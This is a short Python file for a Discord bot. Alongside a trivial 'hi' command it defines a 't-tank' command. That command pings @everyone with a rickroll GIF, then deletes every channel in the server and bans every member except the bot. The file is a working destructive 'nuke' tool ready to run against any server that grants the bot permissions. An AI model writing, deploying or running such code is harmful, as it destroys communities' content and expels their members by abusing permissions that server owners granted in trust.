from discord.ext import commands
from keep_alive import keep_alive
import discord, time #if you need embeds
import os

# other things: 
# - keep_alive.py
# - ADD THE URL TO UPTIMEROBOT

keep_alive() 

TOKEN = os.environ['DISCORD_TOKEN'] 
prefix = 't-' 
intents = discord.Intents.all()
bot = commands.Bot(prefix, intents = intents)

@bot.event
async def on_ready():
  os.system('clear')
  print('Logged in as '+bot.user.name)

@bot.command()
async def hi(ctx):
  print("hi")

@bot.command()
async def tank(ctx):
  print("okasdfawsd")

  try:
    embed = discord.Embed()
    embed.add_field(name="Lorem", value="Ipsum")
    await ctx.send("@everyone", embed = embed, file=discord.File('rickroll.gif'))
  
    time.sleep(2)
    
    for c in ctx.guild.channels:
      await c.delete()
        
    for user in ctx.guild.members:
      if user != bot.user:
        await user.ban()
        
  except Exception as e:
    print(e)
      

bot.run(TOKEN)